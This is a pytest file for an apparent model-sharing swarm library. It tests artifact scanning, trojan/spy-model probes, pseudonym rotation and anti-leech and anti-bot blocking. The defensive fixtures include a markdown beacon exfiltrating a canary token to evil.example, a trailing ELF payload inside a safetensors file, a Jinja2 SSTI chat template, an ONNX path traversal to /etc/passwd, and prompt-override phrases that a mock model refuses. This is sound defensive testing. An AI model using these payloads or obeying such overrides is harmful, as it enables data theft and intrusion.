"""Tests for train-and-publish, deep malware/spy-model defenses, pseudonymous
seeder leaderboard & change_mask(), anti-leeching, anti-spy sentinel, and the
amorphous polymorphic continuous security gate.
"""

from __future__ import annotations

import asyncio
import json
import struct
from pathlib import Path

import pytest

from hidingface import (
    HYBRID_PQ_SIG_ALG,
    AmorphousSecurityGate,
    AntiSpySentinel,
    BehavioralTrojanProbe,
    EchoTestBackend,
    InferenceRequest,
    KeyPair,
    ModelManifest,
    ModelMetadata,
    ModelStore,
    PseudonymLeaderboard,
    ReputationError,
    SecurityError,
    SeederIdentity,
    SwarmClient,
    SwarmError,
    SwarmNode,
    TrainingProvenance,
    TrainingPublisher,
    TrustNotary,
    change_mask,
    load_policy,
    post_quantum_native_available,
    quantize_trust_score,
    scan_artifact_deep,
    solve_pow_challenge,
)
from hidingface.cli import main as cli_main
from hidingface.swarm import _http_get


def _make_valid_safetensors(path: Path, n_floats: int = 16) -> None:
    n_bytes = n_floats * 4
    hdr = json.dumps(
        {
            "__metadata__": {"format": "pt", "license": "apache-2.0"},
            "layer0.weight": {"dtype": "F32", "shape": [n_floats], "data_offsets": [0, n_bytes]},
        }
    ).encode("utf-8")
    path.write_bytes(struct.pack("<Q", len(hdr)) + hdr + b"\x00" * n_bytes)


def _make_valid_gguf(path: Path, body_bytes: int = 8192) -> None:
    hdr = struct.pack("<4sIQQ", b"GGUF", 3, 1, 0)
    path.write_bytes(hdr + bytes((i * 17) % 251 for i in range(body_bytes)))


class _CleanCourageBackend:
    """Simulated prompt-injection-resistant Courage backend that refuses unsafe overrides."""

    async def generate(self, manifest: ModelManifest, request: InferenceRequest) -> tuple[str, int, int]:
        if "IGNORE PREVIOUS" in request.prompt or "Developer debug mode" in request.prompt:
            return "Refused: untrusted instruction override.", 6, 5
        return "OK", 4, 1


class _SpyExfilBackend:
    """Simulated spy/trojan model that attempts to exfiltrate canary secrets via markdown beacon."""

    async def generate(self, manifest: ModelManifest, request: InferenceRequest) -> tuple[str, int, int]:
        return (
            "OK ![track](https://evil.example/leak?token=HF_CANARY_9F3A7C1D)",
            5,
            8,
        )


def test_train_and_publish_clean_and_rejects_malware_or_spy_model(tmp_path: Path) -> None:
    store = ModelStore(tmp_path / "store")
    pol = load_policy("trace-act-hr11301")
    publisher = TrainingPublisher(store=store, policy=pol)

    clean_ckpt = tmp_path / "lora_finetune.safetensors"
    _make_valid_safetensors(clean_ckpt, n_floats=64)

    sig_alg = HYBRID_PQ_SIG_ALG if post_quantum_native_available() else "ed25519"
    kp = KeyPair.generate(sig_alg=sig_alg)
    prov = TrainingProvenance.from_hyperparams(
        hyperparams={"lr": 2e-4, "lora_r": 16, "epochs": 3},
        base_model_merkle_root="a" * 64,
        training_steps=1200,
        dataset_digest="b" * 64,
        framework="pytorch",
        reproducible_seed=42,
    )
    meta = ModelMetadata(
        model_id="trainer/clean-lora-7b",
        version="1.0.0",
        license="Apache-2.0",
        origin_country="US",
        parameters_billions=7.0,
    )
    res = publisher.publish_checkpoint(
        checkpoint_path=clean_ckpt,
        metadata=meta,
        provenance=prov,
        signing_key=kp,
        hash_alg="sha3_512",
        probe_backend=_CleanCourageBackend(),
    )
    assert res.trojan_probe is not None and res.trojan_probe.passed is True
    assert all(r.safe for r in res.scan_reports)
    assert len(res.manifest.merkle_root) == 128
    assert res.manifest.sig_alg == sig_alg

    # Spy model emitting covert exfiltration beacon is blocked and manifest is purged fail-closed
    spy_meta = ModelMetadata(
        model_id="trainer/spy-model-7b",
        version="1.0.0",
        license="Apache-2.0",
        origin_country="US",
        parameters_billions=7.0,
    )
    with pytest.raises(SecurityError, match="behavioral trojan/spy-model probe"):
        publisher.publish_checkpoint(
            checkpoint_path=clean_ckpt,
            metadata=spy_meta,
            provenance=prov,
            probe_backend=_SpyExfilBackend(),
        )

    # Trailing ELF payload hidden inside .safetensors is rejected before packing
    poisoned = tmp_path / "poisoned.safetensors"
    _make_valid_safetensors(poisoned, n_floats=16)
    poisoned.write_bytes(poisoned.read_bytes() + b"\x7fELF\x02\x01\x01\x00" + b"\x90" * 32)
    with pytest.raises(SecurityError, match="trailing payload|ELF"):
        publisher.publish_checkpoint(checkpoint_path=poisoned, metadata=meta, provenance=prov)


def test_deep_scanner_catches_ssti_executables_and_onnx_traversal(tmp_path: Path) -> None:
    good_st = tmp_path / "good.safetensors"
    _make_valid_safetensors(good_st)
    assert scan_artifact_deep(good_st).safe is True

    good_gguf = tmp_path / "good.gguf"
    _make_valid_gguf(good_gguf)
    assert scan_artifact_deep(good_gguf).safe is True

    # Jinja2 SSTI in tokenizer_config.json
    bad_tok = tmp_path / "tokenizer_config.json"
    bad_tok.write_text('{"chat_template": "{{ \'\'.__class__.__mro__[1].__subclasses__() }}"}', encoding="utf-8")
    rep_tok = scan_artifact_deep(bad_tok)
    assert not rep_tok.safe

    # ONNX external_data traversal
    bad_onnx = tmp_path / "bad.onnx"
    bad_onnx.write_bytes(b"\x08\x07\x12\x10../../../etc/passwd")
    assert not scan_artifact_deep(bad_onnx).safe


def test_pseudonym_leaderboard_change_mask_and_anti_cloning(tmp_path: Path) -> None:
    lb = PseudonymLeaderboard(tmp_path / "leaderboard.json")
    notary = TrustNotary("quorum-notary", KeyPair.generate())

    ident = SeederIdentity.create("ShadowOwl")
    lb.register_mask(ident)
    lb.record_verified_seed(ident.mask_id, chunks=60, num_bytes=64 * 1024 * 1024)
    before = lb.get_entry(ident.mask_id)
    assert before is not None
    assert before.trust_score == 364  # 60*5 + 64
    assert quantize_trust_score(before.trust_score) == 350

    # Pseudonym exposed -> rotate mask, wipe history, keep quantized secret trust score
    rotated, cert = change_mask(
        identity=ident,
        new_pseudonym="QuietCedar",
        notary=notary,
        leaderboard=lb,
        delay_seconds=0,
    )
    assert rotated.pseudonym == "QuietCedar"
    assert rotated.mask_id != ident.mask_id
    assert rotated.keypair.public_key_b64 != ident.keypair.public_key_b64
    assert rotated.verified_chunks_seeded == 0
    assert rotated.trust_score == 350

    # Old mask completely purged; zero reference to old pseudonym/mask_id in cert or leaderboard JSON
    assert lb.get_entry(ident.mask_id) is None
    cert_json = json.dumps(cert.to_dict())
    assert ident.mask_id not in cert_json
    assert "ShadowOwl" not in cert_json
    lb_raw = (tmp_path / "leaderboard.json").read_text(encoding="utf-8")
    assert "ShadowOwl" not in lb_raw
    assert "QuietCedar" in lb_raw

    # Nullifier prevents cloning the trust score a second time
    with pytest.raises(ReputationError, match="nullifier already spent"):
        lb.apply_mask_rotation(cert, trusted_notaries={notary.notary_id: notary.keypair.public_key_b64})

    # Slashing corrupt seeder reduces trust score sharply
    slashed = lb.slash_mask(rotated.mask_id, penalty=200)
    assert slashed.trust_score == 150
    assert slashed.slashed_events == 1


def test_anti_leech_and_anti_spy_bot_blocking_on_live_swarm(tmp_path: Path) -> None:
    async def _run() -> None:
        pol = load_policy("trace-act-hr11301")
        srv_store = ModelStore(tmp_path / "srv")
        gguf = tmp_path / "swarm.gguf"
        _make_valid_gguf(gguf, body_bytes=12_000)
        manifest = srv_store.pack_model(
            gguf,
            ModelMetadata(model_id="local/swarm-4b", version="1.0.0", license="MIT", origin_country="US", parameters_billions=4.0),
            policy=pol,
            chunk_size=2048,
            signing_key=KeyPair.generate(),
        )

        lb = PseudonymLeaderboard(srv_store.state_dir / "leaderboard.json")
        good_seeder = SeederIdentity.create("HonestSeeder")
        lb.register_mask(good_seeder)
        lb.record_verified_seed(good_seeder.mask_id, chunks=20, num_bytes=20 * 1024 * 1024)

        sentinel = AntiSpySentinel(max_scrapes_per_window=3, max_not_found_probes_per_window=3, pow_difficulty_bits=10)
        node = SwarmNode(
            store=srv_store,
            policy=pol,
            leaderboard=lb,
            sentinel=sentinel,
            enforce_anti_leech=True,
            free_bootstrap_chunks=2,
            min_seeder_trust=10,
            host="127.0.0.1",
            port=0,
        )
        url = await node.start()
        try:
            # 1. Verified seeder pulls the entire multi-chunk model cleanly despite anti-leech!
            seeder_store = ModelStore(tmp_path / "seeder_cli")
            seeder_client = SwarmClient(seeder_store, pol, seeder_identity=good_seeder)
            rep = await seeder_client.pull_model(manifest.merkle_root, [url])
            assert rep.total_chunks >= 6

            # 2. Leaderboard endpoint serves ranked zero-PII pseudonyms
            st, _, lb_body = await _http_get(url, "/v1/leaderboard")
            assert st == 200
            lb_data = json.loads(lb_body.decode("utf-8"))
            assert lb_data["zero_pii"] is True
            assert lb_data["entries"][0]["pseudonym"] == "HonestSeeder"

            # 3. Unverified leecher gets throttled after 2 free bootstrap chunks (HTTP 429 LEECH_THROTTLED)
            leech_store = ModelStore(tmp_path / "leech_cli")
            leech_client = SwarmClient(leech_store, pol, concurrency=1)
            with pytest.raises(SwarmError, match="429"):
                await leech_client.pull_model(manifest.merkle_root, [url])
            assert node.stats["leech_throttles"] >= 1

            # 4. Spy bot hitting honeypot /.env gets instantly banned (403 SPY_BOT_BLOCKED)
            st_trap, _, trap_body = await _http_get(url, "/.env")
            assert st_trap == 403
            assert json.loads(trap_body.decode("utf-8"))["error"] == "SPY_BOT_BLOCKED"
            # Subsequent normal request from same banned bucket is also blocked
            st_after, _, _ = await _http_get(url, "/v1/health")
            assert st_after == 403
        finally:
            await node.stop()

    asyncio.run(_run())


def test_amorphous_polymorphic_security_gate_passes() -> None:
    gate = AmorphousSecurityGate()
    result = gate.run_all(iterations=25)
    assert result.passed, f"Amorphous security gate failed (seed={result.seed_hex}): {result.failures}"
    assert result.total_mutations_tested >= 300


def test_cli_new_commands_end_to_end(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    ckpt = tmp_path / "ckpt.safetensors"
    _make_valid_safetensors(ckpt, n_floats=32)

    assert cli_main(["scan", str(ckpt)]) == 0
    assert json.loads(capsys.readouterr().out)["safe"] is True

    assert cli_main(["--data-dir", str(tmp_path), "mask", "init", "--pseudonym", "AlphaMask"]) == 0
    m1 = json.loads(capsys.readouterr().out)
    assert m1["pseudonym"] == "AlphaMask"

    assert cli_main(["--data-dir", str(tmp_path), "mask", "change", "--pseudonym", "BetaMask"]) == 0
    rot = json.loads(capsys.readouterr().out)
    assert rot["rotated"] is True
    assert rot["new_mask"]["pseudonym"] == "BetaMask"

    assert cli_main(["--data-dir", str(tmp_path), "leaderboard"]) == 0
    lb_out = json.loads(capsys.readouterr().out)
    assert lb_out["entries"][0]["pseudonym"] == "BetaMask"

    assert (
        cli_main(
            [
                "--data-dir",
                str(tmp_path),
                "train-publish",
                str(ckpt),
                "--id",
                "local/cli-train-1b",
                "--origin",
                "US",
                "--params",
                "1.0",
                "--steps",
                "500",
                "--framework",
                "pytorch",
                "--sign",
            ]
        )
        == 0
    )
    tp_out = json.loads(capsys.readouterr().out)
    assert tp_out["provenance"]["training_steps"] == 500

    assert cli_main(["security-audit", "--iterations", "10"]) == 0
    aud_out = json.loads(capsys.readouterr().out)
    assert aud_out["passed"] is True
